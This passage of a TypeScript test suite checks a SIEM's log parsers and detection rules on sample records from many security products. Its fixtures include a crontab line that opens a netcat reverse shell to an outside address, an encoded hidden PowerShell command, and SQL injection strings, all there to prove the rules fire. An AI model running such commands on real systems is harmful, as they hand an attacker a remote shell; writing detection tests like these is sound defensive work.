    attr: { remote: "10.4.2.9:52110", connectionId: 91, connectionCount: 12 } }));
  ok(mi?.level === "info" && !mi?.fields?.outcome,
    `3bz: an ordinary mongod record keeps the server's own severity (got ${mi?.level})`);
}

// ── 3ca. Five products, and the fields they had all along ──────────────────
{
  // Sophos put the TENANT ID in the user column. Its own comment said
  // "customer_id is only a tenant id" and the fallback used it anyway, so every
  // alert in the estate carried one shared value there — worse than an empty
  // column, because an empty one cannot be counted while this one groups
  // unrelated endpoints under a single "account".
  const sp: any = parseLogLine(JSON.stringify({ id: "9f2b", created_at: "2026-08-20T12:18:00.000Z",
    severity: "high", type: "Event::Endpoint::Ransomware::CryptoGuardDetection",
    location: "WKS-22", source: "jrivera@acme.com", group: "RUNTIME_DETECTIONS",
    customer_id: "acme", threat: "CryptoGuard",
    description: "Ransomware detected in C:\\Users\\jrivera\\Documents" }));
  ok(sp?.user !== "acme",
    `3ca: a tenant id is not a principal (got ${sp?.user})`);
  ok(sp?.user === "jrivera@acme.com",
    `3ca: Sophos names the affected principal in source (got ${sp?.user})`);
  ok(/C:\\Users\\jrivera\\Documents/.test(String(sp?.message ?? "")),
    `3ca: where the ransomware was found is what an analyst acts on (got ${sp?.message})`);
  // When `source` is an endpoint name rather than a principal it must NOT
  // become the user — guessing would put a hostname in the account column.
  const spHost: any = parseLogLine(JSON.stringify({ id: "9f2c", created_at: "2026-08-20T12:19:00.000Z",
    severity: "medium", type: "Event::Endpoint::WebControlViolation", location: "WKS-23",
    source: "WKS-23", customer_id: "acme" }));
  ok(!spHost?.user,
    `3ca: an endpoint name in source is not promoted to the user column (got ${spHost?.user})`);

  // Squid's field 8 is rfc931 — the proxy-authenticated user — and the capture
  // stopped at field 7.
  const sq: any = parseLogLine('1787059680.114    231 10.4.9.22 TCP_DENIED/403 3521 CONNECT pastebin.com:443 jrivera HIER_NONE/- text/html');
  ok(sq?.user === "jrivera",
    `3ca: a denied CONNECT names the person, not only the workstation (got ${sq?.user})`);
  const sqAnon: any = parseLogLine('1787059680.114    231 10.4.9.22 TCP_MISS/200 3521 GET http://example.com/ - DIRECT/93.184.216.34 text/html');
  ok(!sqAnon?.user,
    `3ca: Squid's "-" is not a username (got ${sqAnon?.user})`);

  // F5 ASM carried every field an analyst needs and made none of them findable:
  // `message` was the raw 500-character record.
  const f5: any = parseLogLine('<134>Aug 20 12:12:00 bigip1 ASM:unit_hostname="bigip1",management_ip_address="10.1.1.5",policy_name="prod_policy",violations="SQL-Injection",support_id="1234567890",request_status="blocked",ip_client="203.0.113.7",method="POST",query_string="id=1",sig_ids="200001834",sig_names="SQL-INJ UNION SELECT",date_time="2026-08-20 12:12:00",severity="Critical",attack_type="SQL-Injection",uri="/search"');
  ok(f5?.fields?.supportId === "1234567890",
    `3ca: support_id is the identifier that pulls the full request back from ASM (got ${f5?.fields?.supportId})`);
  ok(f5?.fields?.violation === "SQL-Injection" && f5?.fields?.signatureName === "SQL-INJ UNION SELECT",
    `3ca: the violation and the signature that matched are columns (got ${JSON.stringify(f5?.fields)})`);
  ok(!/unit_hostname=/.test(String(f5?.message ?? "")),
    `3ca: the message is the event, not the raw record (got ${String(f5?.message).slice(0, 80)})`);

  // The Jenkins audit-trail plugin writes `<uri> by <user> from <ip>` and
  // nothing looked for it, so every audited action was actorless. `/scriptText`
  // is the Groovy script console: arbitrary code on the controller, with access
  // to every credential the instance holds, and it read at info.
  const jk: any = parseLogLine('<134>Aug 20 12:16:00 ci01 jenkins: /scriptText by jrivera from 10.4.9.31');
  ok(jk?.user === "jrivera" && jk?.sourceIp === "10.4.9.31",
    `3ca: the plugin states who and from where (got user=${jk?.user} ip=${jk?.sourceIp})`);
  ok(jk?.level === "warn" && jk?.fields?.requestUrl === "/scriptText",
    `3ca: the script console is not an ordinary page view (got ${jk?.level} ${jk?.fields?.requestUrl})`);
  const jkJob: any = parseLogLine('<134>Aug 20 12:17:00 ci01 jenkins: /job/build-app/142/ by deploybot from 10.4.9.31');
  ok(jkJob?.user === "deploybot" && jkJob?.level === "info",
    `3ca: an ordinary job URL stays at info (got ${jkJob?.level})`);

  // Auth0 had no parser: an entire IdP's authentication stream reached the
  // generic JSON fallback, where a two-letter type code means nothing.
  const a0f: any = parseLogLine(JSON.stringify({ date: "2026-08-20T12:08:00.000Z", type: "fp",
    description: "Wrong email or password.", connection: "Username-Password-Authentication",
    client_name: "Acme Portal", ip: "203.0.113.90", user_name: "jrivera@acme.com",
    user_agent: "Mozilla/5.0", log_id: "9f2b", isMobile: false }));
  ok(String(a0f?.source ?? "") === "auth0",
    `3ca: an Auth0 tenant log is an Auth0 record (got ${a0f?.parserUsed})`);
  ok(a0f?.level === "warn" && a0f?.fields?.outcome === "failure" && a0f?.user === "jrivera@acme.com",
    `3ca: "fp" is a failed login, not an informational event (got ${a0f?.level}/${a0f?.fields?.outcome})`);
  const a0b: any = parseLogLine(JSON.stringify({ date: "2026-08-20T12:09:00.000Z", type: "limit_wc",
    description: "Too many failed logins from this IP", ip: "203.0.113.90",
    client_name: "Acme Portal", log_id: "9f2c" }));
  ok(a0b?.level === "error" && a0b?.sourceIp === "203.0.113.90",
    `3ca: Auth0 blocking an address for abuse is the state a rule exists to find (got ${a0b?.level})`);
  const a0s: any = parseLogLine(JSON.stringify({ date: "2026-08-20T12:10:00.000Z", type: "s",
    description: "Login successful", connection: "Username-Password-Authentication",
    client_name: "Acme Portal", ip: "10.4.2.9", user_name: "jrivera@acme.com", log_id: "9f2d" }));
  ok(a0s?.level === "info" && a0s?.fields?.outcome === "success",
    `3ca: a successful login stays at info (got ${a0s?.level})`);
  // The gate is a known code PLUS an Auth0-only field. A bare short `type` must
  // not be enough, or this becomes the over-broad kind of gate it replaces.
  const notA0: any = parseLogLine(JSON.stringify({ date: "2026-08-20T12:12:00.000Z", type: "s",
    message: "some other product's record" }));
  ok(String(notA0?.source ?? "") !== "auth0",
    `3ca: a bare two-letter type is not an Auth0 record (got ${notA0?.parserUsed})`);
}

// ── 3cb. Two wrong vendors, an empty message, and an empty assignment ──────
{
  // Cloudflare Gateway's DNS half had a parser and its HTTP half did not, so a
  // blocked request reached no Cloudflare parser — and was claimed instead by
  // the CyberArk audit gate, which accepted ANY record carrying a `PolicyID`.
  // `PolicyID` belongs to every cloud policy engine there is; `SafeName` is
  // CyberArk's own container concept and is what the gate keeps.
  const cf: any = parseLogLine(JSON.stringify({ Datetime: "2026-08-20T12:22:00Z",
    Action: "block", PolicyName: "Block Uncategorized", PolicyID: "9f2b",
    Email: "n.okafor@acme.com", SourceIP: "10.4.9.22", DestinationIP: "203.0.113.66",
    HTTPHost: "kj3x9nals.duckdns.org", HTTPMethod: "POST",
    URL: "https://kj3x9nals.duckdns.org/u", UserAgent: "curl/7.68.0",
    DeviceName: "LAPTOP-4471", URLCategoryNames: ["Newly Seen Domains"], HTTPStatusCode: 403 }));
  ok(!/cyberark/i.test(String(cf?.source ?? "") + String(cf?.parserUsed ?? "")),
    `3cb: a PolicyID is not a CyberArk Safe (got ${cf?.parserUsed}/${cf?.source})`);
  ok(String(cf?.source ?? "") === "cloudflare-gateway" && cf?.user === "n.okafor@acme.com"
     && cf?.sourceIp === "10.4.9.22",
    `3cb: Gateway's HTTP half states the actor and the address (got ${cf?.parserUsed} user=${cf?.user})`);
  ok(cf?.level === "warn" && /Newly Seen Domains/.test(String(cf?.message ?? "")),
    `3cb: a policy block names the category it blocked on (got ${cf?.level} ${cf?.message})`);
  // A genuine CyberArk record still parses — the gate was narrowed, not removed.
  const ca: any = parseLogLine(JSON.stringify({ product: "CyberArk", Action: "Retrieve password",
    SafeName: "Windows-Domain-Admins", UserName: "jrivera", Time: "2026-08-20T12:31:00Z" }));
  ok(/cyberark/i.test(String(ca?.source ?? "")),
    `3cb: a record naming a CyberArk Safe is still CyberArk (got ${ca?.parserUsed})`);

  // Citrix NetScaler writes SQL Server's exact words without SQL Server's
  // quotes. The MSSQL gate's own comment named the quoted form and the regex
  // stopped one character short of it.
  const adc: any = parseLogLine('<134>Aug 20 12:32:00 ns1 08/20/2026:12:32:00 GMT ns1 0-PPE-0 : default AAA Message 4412 0 :  "Login failed for user jrivera. Reason: Invalid credentials. Client IP 203.0.113.90"');
  ok(String(adc?.parserUsed ?? "") !== "mssql" && adc?.category === "authentication",
    `3cb: an ADC login failure is not a SQL Server database event (got ${adc?.parserUsed}/${adc?.category})`);
  ok(adc?.user === "jrivera",
    `3cb: the rejected account carries no trailing full stop (got ${adc?.user})`);
  const sql: any = parseLogLine("2026-08-20 12:32:00.11 Logon       Login failed for user 'sa'. Reason: Password did not match that for the login provided. [CLIENT: 203.0.113.90]");
  ok(String(sql?.parserUsed ?? "") === "mssql",
    `3cb: SQL Server's own quoted phrasing still reaches MSSQL (got ${sql?.parserUsed})`);

  // PAN-OS records end in a run of empty padding columns, and the message was
  // built from the LAST of them — so it stopped at the colon while the threat
  // name, the severity, the URI and the verdict sat unread in the same line.
  const pan: any = parseLogLine('1,2026/08/20 12:24:00,013201001231,THREAT,vulnerability,2561,2026/08/20 12:24:00,203.0.113.7,10.4.2.20,0.0.0.0,0.0.0.0,allow-web,jrivera,,web-browsing,vsys1,untrust,trust,ethernet1/1,ethernet1/2,LOG-Profile,2026/08/20 12:24:00,12345,1,44231,443,0,0,0x2000,tcp,reset-both,"/cgi-bin/.%2e/",Apache Struts OGNL Injection(30801),any,critical,client-to-server,987654,0x0,US,10.0.0.0-10.255.255.255,,,0,,,,,,,,');
  ok(/Apache Struts OGNL Injection/.test(String(pan?.message ?? "")),
    `3cb: the threat PAN-OS named is in the message (got ${pan?.message})`);
  ok(/severity=critical/.test(String(pan?.message ?? "")) && /reset-both/.test(String(pan?.message ?? "")),
    `3cb: the severity PAN-OS stated and the action it took are in the message (got ${pan?.message})`);
  ok(pan?.fields?.threatName === "Apache Struts OGNL Injection(30801)"
     && pan?.fields?.statedSeverity === "critical",
    `3cb: …and are columns, not only prose (got ${JSON.stringify(pan?.fields)})`);
  ok(pan?.fields?.deviceSerial === "013201001231",
    `3cb: the firewall's serial is its own field (got ${pan?.fields?.deviceSerial})`);
  ok(pan?.user === "jrivera",
    `3cb: the source-user column is still read (got ${pan?.user})`);
  // The positional reads are VALIDATED, so a record whose layout does not match
  // omits the field rather than labelling a port as a severity.
  const panShift: any = parseLogLine('1,2026/08/20 12:24:00,013201001231,TRAFFIC,end,2561,2026/08/20 12:24:00,10.4.2.20,10.4.2.21,0.0.0.0,0.0.0.0,allow-int,,,ssl,vsys1,trust,trust,eth1,eth2,LOG,2026/08/20 12:24:00,12346,1,5001,443,0,0,0x0,tcp,allow,,,,,,,,,,,,,,,,,,,,,,,,,,,,,');
  ok(!panShift?.fields?.statedSeverity,
    `3cb: an empty severity column is not invented (got ${panShift?.fields?.statedSeverity})`);

  // Delinea appended every clause unconditionally, so a record that states no
  // result — most of them — ended in `result=`, read as "blank" not "absent".
  const dl: any = parseLogLine(JSON.stringify({ EventTime: "2026-08-20T12:38:00Z", Action: "VIEW",
    SecretName: "prod-db-root", SecretId: 4412, FolderPath: "\\Production\\Databases",
    UserName: "jrivera", UserId: 91, IpAddress: "10.4.9.31", ItemType: "Secret", Notes: "" }));
  ok(!/result=\s*$/.test(String(dl?.message ?? "")) && !/\w+=\s(?:\w+=|$)/.test(String(dl?.message ?? "")),
    `3cb: an absent result is not an empty assignment (got ${dl?.message})`);
  ok(/prod-db-root/.test(String(dl?.message ?? "")) && dl?.user === "jrivera",
    `3cb: the secret read and who read it survive the change (got ${dl?.message})`);
}

// ── 3cc. A delimiter, a status, and three raw lines ────────────────────────
{
  // Check Point's Log Exporter separates fields with a PIPE and no spaces. The
  // bare-value class was `\S+`, so the first `key=` swallowed the whole
  // remainder of the line: `action` came back as a hundred-character string and
  // `src`/`dst`/`rule_name` were never keys at all.
  const cp: any = parseLogLine('<134>Aug 20 13:10:00 cp-mgmt CheckPoint: time=1787064600|hostname=cp-gw1|product=VPN-1 & FireWall-1|action=Drop|origin=10.1.1.1|src=203.0.113.66|dst=10.4.2.20|proto=6|service=3389|s_port=44231|rule_name=Block-RDP-Inbound|rule_uid=9f2b|ifdir=inbound|ifname=eth0|layer_name=Network|match_id=12');
  ok(cp?.sourceIp === "203.0.113.66" && cp?.destinationIp === "10.4.2.20",
    `3cc: a pipe ends a value (got ${cp?.sourceIp} → ${cp?.destinationIp})`);
  ok(String(cp?.action ?? "").length < 20,
    `3cc: the action is a verdict, not the rest of the line (got ${cp?.action})`);
  ok(cp?.fields?.ruleName === "Block-RDP-Inbound" && cp?.hostname === "cp-gw1",
    `3cc: the rule that dropped it and the gateway that ran it (got ${JSON.stringify(cp?.fields)})`);
  // "VPN-1 & FireWall-1" is Check Point's own name for the FIREWALL blade. A
  // substring test for "vpn" filed every ordinary drop under the VPN category —
  // a mislabel only reachable once `product` began parsing at all.
  ok(cp?.category === "firewall" && String(cp?.source ?? "") === "checkpoint",
    `3cc: the firewall blade is not a VPN (got ${cp?.category}/${cp?.source})`);

  // SentinelOne's message was the threat NAME alone, so a threat still sitting
  // at not_mitigated and one that was quarantined produced the identical
  // string — and `not_mitigated` fell out of the verdict vocabulary entirely,
  // which is the same trap the Sophos cleanup path hit.
  const s1: any = parseLogLine(JSON.stringify({ id: "9f2b", createdAt: "2026-08-20T13:16:00.000Z",
    threatInfo: { threatName: "mimikatz.exe", classification: "Malware", confidenceLevel: "malicious",
      mitigationStatus: "not_mitigated", filePath: "C:\\Users\\jrivera\\Downloads\\mimikatz.exe",
      sha256: "c".repeat(64), incidentStatus: "unresolved" },
    agentRealtimeInfo: { agentComputerName: "WKS-22", agentOsName: "Windows 10",
      agentIpV4: "10.4.9.22" } }));
  ok(/not_mitigated/.test(String(s1?.message ?? "")) && /Malware/.test(String(s1?.message ?? "")),
    `3cc: whether the endpoint product contained it IS the record (got ${s1?.message})`);
  ok(s1?.action === "allow",
    `3cc: an uncontained threat reaches a recognised not-contained verdict (got ${s1?.action})`);
  ok(s1?.sourceIp === "10.4.9.22",
    `3cc: agentRealtimeInfo was read for the hostname and not for the address (got ${s1?.sourceIp})`);
  // A contained one must still read as contained, or the distinction is lost
  // in the other direction.
  const s1ok: any = parseLogLine(JSON.stringify({ id: "9f2c", createdAt: "2026-08-20T13:17:00.000Z",
    threatInfo: { threatName: "eicar.com", classification: "Malware", mitigationStatus: "mitigated" },
    agentRealtimeInfo: { agentComputerName: "WKS-23", agentIpV4: "10.4.9.23" } }));
  ok(s1ok?.action !== "allow",
    `3cc: a quarantined threat is not reported as allowed (got ${s1ok?.action})`);

  // FortiGate almost always sends a `msg=`, and on a UTM record it is a generic
  // sentence while the specifics sit in their own keys — so the composed
  // fallback that named them was never reached.
  const fg: any = parseLogLine('<189>date=2026-08-20 time=13:08:00 devname="FG100F" devid="FG100FT000000001" logid="0316013056" type="utm" subtype="webfilter" eventtype="ftgd_blk" level="warning" policyid=12 srcip=10.4.9.22 srcport=51234 dstip=203.0.113.66 dstport=443 proto=6 service="HTTPS" hostname="kj3x9nals.duckdns.org" action="blocked" url="/u" msg="URL belongs to a denied category in policy" cat=26 catdesc="Malicious Websites" user="jrivera"');
  ok(/kj3x9nals\.duckdns\.org/.test(String(fg?.message ?? "")) && /Malicious Websites/.test(String(fg?.message ?? "")),
    `3cc: the domain blocked and the category it was blocked under (got ${fg?.message})`);
  ok(fg?.hostname === "FG100F" && fg?.fields?.destinationHost === "kj3x9nals.duckdns.org",
    `3cc: on a UTM record 'hostname=' is the destination, not the device (got host=${fg?.hostname})`);

  // pfSense's message was the raw CSV — thirty tokens in which the parser had
  // already located everything and then showed none of it.
  const pf: any = parseLogLine('<134>Aug 20 13:18:00 pfsense filterlog: 5,,,1000000103,igb0,match,block,in,4,0x0,,64,54321,0,DF,6,tcp,60,203.0.113.66,10.4.2.20,44231,3389,0,S,1234567,,29200,,mss;sackOK;TS;nop;wscale');
  ok(!/,,,/.test(String(pf?.message ?? "")) && /203\.0\.113\.66:44231/.test(String(pf?.message ?? "")),
    `3cc: the message is the decision, not the CSV (got ${pf?.message})`);
  // `ruleId`, not `ruleName` — this assertion's own words are "the ID an admin
  // looks the rule up by", and a pfSense tracker number is exactly that. It
  // pinned the number in the NAME column, which is where all twelve of the
  // corpus's rule names were rule numbers. See
  // tests/the-rule-that-fired-and-the-file-it-names.test.ts section 5.
  ok(pf?.fields?.ruleId === "1000000103" && pf?.fields?.interface === "igb0"
     && pf?.fields?.direction === "inbound",
    `3cc: the tracker is the id an admin looks the rule up by (got ${JSON.stringify(pf?.fields)})`);

  // Wazuh/OSSEC ingest is deliberately NOT supported. There was a dedicated
  // parser; it was removed. What matters here is that its absence stays honest —
  // no parser may claim a Wazuh alert as a Wazuh record, because a record that
  // looks parsed is how removed ingest gets mistaken for working ingest.
  const wz: any = parseLogLine(JSON.stringify({ timestamp: "2026-08-20T13:20:00.114+0000",
    rule: { level: 10, description: "Multiple authentication failures followed by a success",
      id: "40112", mitre: { id: ["T1110"], tactic: ["Credential Access"] },
      firedtimes: 3, groups: ["authentication_success", "pci_dss_10.2.5"] },
    agent: { id: "004", name: "web-7f", ip: "10.4.2.20" }, manager: { name: "wazuh-mgr" },
    full_log: "Accepted password for root from 203.0.113.66 port 44231 ssh2",
    data: { srcip: "203.0.113.66", srcport: "44231", dstuser: "root" },
    decoder: { name: "sshd" }, location: "/var/log/secure" }));
  ok(!/wazuh|ossec/i.test(String(wz?.source ?? "")) && !/wazuh|ossec/i.test(String(wz?.parserUsed ?? "")),
    `3cc: no parser claims a Wazuh alert as a Wazuh record (source '${wz?.source}', parser '${wz?.parserUsed}')`);
}

// ── 3cd. Rules that speak the language the parser writes ───────────────────
// A condition resolves `log.message` and nothing else — never the raw payload,
// never `fields`. So a rule keyed on a vendor's RAW JSON key names can match a
// fixture and never match an ingested record, and it looks enabled the whole
// time. `tools/audit-rule-vocabulary.ts` measures the whole library; this pins
// the ones fixed here, through the real parser and the real rule text.
{
  const byName = new Map<string, any>();
  for (const r of OUT_OF_BOX_RULES as any[]) byName.set(r.name, r);

  // A pattern_match rule's conditions are ANDed: the record must satisfy every
  // message regex before the rule fires.
  const firesOn = (ruleName: string, message: string): boolean | string => {
    const rule = byName.get(ruleName);
    if (!rule) return `rule "${ruleName}" is not in the library`;
    // Honour `not_regex` too. Filtering to `operator === "regex"` treated a
    // rule's EXCLUSIONS as if they were absent, so this helper reported a rule
    // as firing on a message its own guard blocks — the same blindness the
    // noise script carried until it was corrected.
    const conds = (rule.conditions ?? []).filter(
      (c: any) => c?.field === "message" && typeof c?.value === "string"
        && (c?.operator === "regex" || c?.operator === "not_regex"));
    if (!conds.some((c: any) => c.operator === "regex")) return `rule "${ruleName}" has no message regex`;
    for (const c of conds) {
      let re: RegExp;
      // The engine's own (?i) prefix convention.
      const body = c.value.startsWith("(?i)") ? c.value.slice(4) : c.value;
      const flags = c.value.startsWith("(?i)") ? "i" : "";
      try { re = new RegExp(body, flags); } catch (e: any) { return `bad regex: ${e?.message}`; }
      const hit = re.test(message);
      if (c.operator === "regex" ? !hit : hit) return false;
    }
    return true;
  };
  const parsedMessage = (line: string): string => {
    let r: any; try { r = parseLogLine(line); } catch { return ""; }
    return String(r?.message ?? "");
  };

  // Pass-the-hash. The rule matched only the raw Windows JSON keys, and the
  // logon parser did not surface KeyLength at all — so both halves had to move
  // before this could fire on anything a SIEM actually stores.
  const pth = parsedMessage(JSON.stringify({ EventTime: "2026-08-06 14:22:31",
    Hostname: "WKS-FIN-014.contoso.local", EventID: 4625, Channel: "Security",
    TargetUserName: "dana.whitfield", TargetDomainName: "CONTOSO", LogonType: 3,
    AuthenticationPackageName: "NTLM", KeyLength: 0, IpAddress: "10.44.12.61",
    Status: "0xc000006d", SubStatus: "0xc0000064", WorkstationName: "KALI" }));
  ok(/keyLength=0/.test(pth) && /auth=NTLM/.test(pth),
    `3cd: the logon parser states the key length (got ${pth})`);
  // Upstream merged `Pass-the-Hash - NTLM Network Logon with Zero Key Length`
  // into `Pass-the-Hash Detected` in 2.1208.0 — the old name is gone, and this
  // assertion started failing with "rule is not in the library" rather than
  // passing vacuously, which is what `firesOn` returning a STRING for a missing
  // rule is for. The behaviour it pins is unchanged: a zero key length fires.
  ok(firesOn("Pass-the-Hash Detected", pth) === true,
    `3cd: …and the pass-the-hash rule fires on it`);
  // An ordinary NTLM logon that negotiated a real key must NOT fire.
  const pthOk = parsedMessage(JSON.stringify({ EventTime: "2026-08-06 14:23:00",
    Hostname: "WKS-FIN-015", EventID: 4624, Channel: "Security",
    TargetUserName: "dana.whitfield", TargetDomainName: "CONTOSO", LogonType: 3,
    AuthenticationPackageName: "NTLM", KeyLength: 128, IpAddress: "10.44.12.62" }));
  ok(firesOn("Pass-the-Hash Detected", pthOk) === false,
    `3cd: a negotiated key length is not a pass-the-hash (got ${pthOk})`);

  // Sysmon Event 1 never put the COMMAND LINE in the message, so every
  // detection written against what was actually run was dark on the highest
  // volume process-execution source there is.
  const sysmon = parsedMessage(JSON.stringify({ EventTime: "2026-08-09 14:22:31",
    Hostname: "FIN-WS-2214", Channel: "Microsoft-Windows-Sysmon/Operational", EventID: 1,
    Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    CommandLine: "powershell.exe -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAA",
    User: "CORP\\amcguire", ParentImage: "C:\\Windows\\System32\\cmd.exe" }));
  ok(/cmd=powershell\.exe -nop -w hidden -enc /.test(sysmon),
    `3cd: Sysmon states what was run (got ${sysmon})`);
  ok(firesOn("Encoded PowerShell Execution", sysmon) === true,
    `3cd: …and the encoded-PowerShell rule fires on it`);

  // Cisco FMC's key-value form leaves the Snort rule name UNQUOTED, and only
  // the quoted spelling was read — so the one text saying WHAT was detected was
  // dropped, and the record fell to a bare "Blocked src -> dst policy=".
  const fmc = parsedMessage("FMC: Priority=1 DeviceUUID=4f2d8a90-1c3b-11ee-9df2-b2a84d4e2a10 EventType=IntrusionEvent Classification=attempted-admin SrcIP=203.0.113.45 DstIP=10.20.4.17 SrcPort=51844 DstPort=443 Protocol=tcp Action=Blocked GID=1 SID=58722 Message=SERVER-WEBAPP Log4j JNDI remote code execution attempt");
  ok(/Log4j JNDI remote code execution attempt/.test(fmc) && !/policy=\s*$/.test(fmc),
    `3cd: the signature FMC matched is the record (got ${fmc})`);
  ok(firesOn("Log4Shell / Log4j Exploit Attempt", fmc) === true,
    `3cd: …and the Log4Shell rule fires on it`);
  // The quoted SFIMS spelling still works — the fix added a form, not replaced one.
  const sfims = parsedMessage('firepower SFIMS: Protocol: TCP, SrcIP: 192.168.1.100, DstIP: 10.0.0.5, SrcPort: 45123, DstPort: 80, GID: 1, SID: 2100498, Message: "GPL ATTACK_RESPONSE id check returned root", InlineResult: Blocked');
  ok(/GPL ATTACK_RESPONSE id check returned root/.test(sfims),
    `3cd: the quoted SFIMS form still reads its signature (got ${sfims})`);

  // Three more rules that named raw keys their parser rewrites.
  const ct = parsedMessage(JSON.stringify({ eventVersion: "1.09", eventTime: "2026-08-20T13:02:00Z",
    eventSource: "iam.amazonaws.com", eventName: "CreateUser", awsRegion: "us-east-1",
    sourceIPAddress: "203.0.113.66", userIdentity: { type: "IAMUser", arn: "arn:aws:iam::123456789012:user/admin",
      accountId: "123456789012", userName: "admin" },
    requestParameters: { userName: "bob" }, eventID: "9f2b", eventType: "AwsApiCall" }));
  ok(firesOn("AWS IAM User Created", ct) === true,
    `3cd: AWS IAM User Created fires on the parsed CloudTrail shape (got ${ct})`);

  const k8s = parsedMessage(JSON.stringify({ kind: "Event", apiVersion: "audit.k8s.io/v1",
    level: "Metadata", auditID: "9f2b", stage: "ResponseComplete",
    requestURI: "/api/v1/namespaces/kube-system/secrets", verb: "list",
    user: { username: "dev-user" }, sourceIPs: ["10.4.9.31"],
    objectRef: { resource: "secrets", namespace: "kube-system" },
    responseStatus: { code: 200 }, requestReceivedTimestamp: "2026-08-20T13:04:00.000Z" }));
  ok(firesOn("Kubernetes Secret Accessed", k8s) === true,
    `3cd: Kubernetes Secret Accessed fires on the parsed audit shape (got ${k8s})`);

  const waf = parsedMessage(JSON.stringify({ timestamp: 1787064000000, formatVersion: 1,
    webaclId: "arn:aws:wafv2:us-east-1:123456789012:regional/webacl/prod/9f",
    terminatingRuleId: "SQLiRule", action: "BLOCK",
    httpRequest: { clientIp: "203.0.113.7", country: "CN", uri: "/login", httpMethod: "POST",
      headers: [{ name: "User-Agent", value: "sqlmap/1.7" }], args: "user=admin%27+OR+1%3D1" } }));
  ok(firesOn("User Agent String Anomaly - Known Malware Tool", waf) === true,
    `3cd: the user-agent rule reads the parsed 'ua=' spelling (got ${waf})`);

  // And the precision fix: `nc ` had no left boundary, so a HIGH-severity
  // persistence alert fired on any cron line containing "maintenance ",
  // "instance ", "sync " or "since ".
  const benignCron = "Aug 20 03:00:01 host CROND[9421]: (root) CMD (/opt/scripts/maintenance /etc/cron.daily/rotate)";
  ok(firesOn("Linux Cron Persistence - Crontab Modified", benignCron) === false,
    `3cd: "maintenance " is not netcat (fired on: ${benignCron})`);
  const realCron = "Aug 20 03:05:11 host crontab[9422]: (root) REPLACE (root) -- entry: */5 * * * * nc -e /bin/sh 203.0.113.66 4444";
  ok(firesOn("Linux Cron Persistence - Crontab Modified", realCron) === true,
    `3cd: a crontab installing a netcat reverse shell still fires`);
}

// ── 3ce. Four records that named themselves and were not heard ─────────────
{
  // ESET writes `threat_name=`, and the capture required `threat` to be
  // followed immediately by = or : — so the underscore made it miss, and the
  // message then ASSERTED `threat=none`. That is not an absence but a claim: a
  // Trojan detection reporting that there was no threat. `level` reads the same
  // variable, so it filed at info too.
  const eset: any = parseLogLine('<134>Aug 20 14:22:00 esetsrv ESET: event_type=Threat_Event ipv4=10.4.9.22 hostname=WKS-22 threat_type=Trojan threat_name=Win32/Agent.ABC scanner_id="On-demand scanner" object_uri="C:\\Users\\jrivera\\Downloads\\invoice.exe" action_taken="cleaned by deleting" username="ACME\\jrivera"');
  ok(!/threat=none/.test(String(eset?.message ?? "")),
    `3ce: a detection does not report that there was no threat (got ${eset?.message})`);
  ok(eset?.fields?.threatName === "Win32/Agent.ABC" && eset?.level === "error",
    `3ce: the threat ESET named, at the level a Trojan deserves (got ${eset?.level} ${eset?.fields?.threatName})`);
  ok(/C:\\Users\\jrivera\\Downloads\\invoice\.exe/.test(String(eset?.message ?? "")),
    `3ce: object_uri is where it was found (got ${eset?.message})`);
  ok(!/\w+=\s(?:\w+=|$)/.test(String(eset?.message ?? "")),
    `3ce: no empty assignments (got ${eset?.message})`);
  // An ESET line with no readable action must NOT claim the threat was allowed.
  const esetQuiet: any = parseLogLine('<134>Aug 20 14:23:00 esetsrv ESET: event_type=FirewallAggregated_Event ipv4=10.4.9.23 hostname=WKS-23 source_uuid=9f2c');
  ok(esetQuiet?.action !== "allow",
    `3ce: an anti-malware product does not report "allow" by default (got ${esetQuiet?.action})`);

  // LEEF: `sev` is a NUMBER on its own 1-10 scale, and the fallback message was
  // the vendor and the event id.
  const leef: any = parseLogLine("LEEF:2.0|Trend Micro|Deep Security Agent|20.0.0.1|4000000|" +
    ["cat=Intrusion Prevention", "name=Apache Struts OGNL Injection", "sev=8",
     "src=203.0.113.7", "dst=10.4.2.20", "dstPort=443", "act=IDS:Reset", "proto=tcp"].join("\t"));
  ok(/Apache Struts OGNL Injection/.test(String(leef?.message ?? "")),
    `3ce: the signature LEEF named is the message, not the vendor and an id (got ${leef?.message})`);
  ok(leef?.level === "error",
    `3ce: sev=8 on LEEF's own 1-10 banding is high (got ${leef?.level})`);
  // …and the low end of that scale must stay low, or the banding is decoration.
  const leefLow: any = parseLogLine("LEEF:2.0|Trend Micro|Deep Security Agent|20.0.0.1|4000001|" +
    ["cat=System", "name=Agent heartbeat", "sev=2", "src=10.4.2.20"].join("\t"));
  ok(leefLow?.level === "info",
    `3ce: sev=2 is not an alert (got ${leefLow?.level})`);
  // A LEEF record that DOES carry msg= keeps its original message shape.
  const leefMsg: any = parseLogLine("LEEF:2.0|IBM|QRadar|1.0|9001|" +
    ["msg=Authentication failed", "sev=5", "src=10.1.1.5"].join("\t"));
  ok(/Authentication failed/.test(String(leefMsg?.message ?? "")),
    `3ce: msg= still wins when present (got ${leefMsg?.message})`);

  // vCenter writes its audit trail as a bracketed sequence and none of it was
  // read: `message` was the raw line and `user` stayed empty.
  const vc: any = parseLogLine('<166>2026-08-20T14:02:00.114Z vcsa01 vpxd 2261 - -  Event [1234567] [1-1] [2026-08-20T14:02:00.114Z] [vim.event.PermissionAddedEvent] [info] [VSPHERE.LOCAL\\svc-backup] [Datacenter-DC1] [1234567] [Permission created for VSPHERE.LOCAL\\svc-backup on Datacenter-DC1, role Administrator, propagating true]');
  ok(vc?.user === "svc-backup" && vc?.fields?.userDomain === "VSPHERE.LOCAL",
    `3ce: vCenter names the principal who acted (got ${vc?.user})`);
  ok(vc?.fields?.operation === "PermissionAddedEvent" && vc?.fields?.targetObject === "Datacenter-DC1",
    `3ce: the event type and the object are columns (got ${JSON.stringify(vc?.fields)})`);
  ok(vc?.level === "warn" && /role Administrator/.test(String(vc?.message ?? "")),
    `3ce: granting Administrator on a datacenter is not routine (got ${vc?.level})`);
  // An ordinary vpxd event stays at info.
  const vcQuiet: any = parseLogLine('<166>2026-08-20T14:03:00.114Z vcsa01 vpxd 2261 - -  Event [1234568] [1-1] [2026-08-20T14:03:00.114Z] [vim.event.VmPoweredOnEvent] [info] [VSPHERE.LOCAL\\ops] [prod-web-01] [1234568] [prod-web-01 on host esx-04 in DC1 is powered on]');
